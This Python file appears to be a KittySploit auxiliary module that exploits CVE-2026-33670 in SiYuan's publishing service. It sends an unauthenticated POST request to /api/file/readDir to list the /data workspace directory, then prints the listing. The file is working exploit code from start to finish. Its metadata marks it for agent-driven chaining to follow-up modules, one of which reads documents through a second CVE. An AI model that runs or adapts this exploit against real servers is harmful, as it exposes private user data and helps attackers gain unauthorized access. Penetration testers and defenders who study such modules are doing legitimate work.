#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-33670 — SiYuan publishing /api/file/readDir workspace listing."""

from __future__ import annotations

import json

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "SiYuan CVE-2026-33670 workspace readDir",
        "description": "Lists /data on the SiYuan publishing API without authentication.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-33670"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-33670"],
        "tags": ["siyuan", "disclosure", "cve-2026-33670", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/siyuan_cve_2026_33670_detect",
                    "auxiliary/admin/http/siyuan_cve_2026_33669_doc_read",
                ],
            },
        },
    }

    list_path = OptString("/data", "Directory to list on publishing service", required=False)

    def run(self):
        path = str(self.list_path or "/data")
        payload = json.dumps({"path": path})
        r = self.http_request(
            "POST",
            "/api/file/readDir",
            headers={"Content-Type": "application/json"},
            data=payload,
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("readDir failed — use publishing port (default 6808)")
            return False
        body = r.text or ""
        if '"name":"emojis"' not in body and '"isDir":true' not in body:
            print_error("Unexpected listing JSON")
            return False
        print_success(f"SiYuan readDir listed {path}")
        print_status(body[:1000])
        self.set_info(severity="high", cve="CVE-2026-33670", path=path)
        return True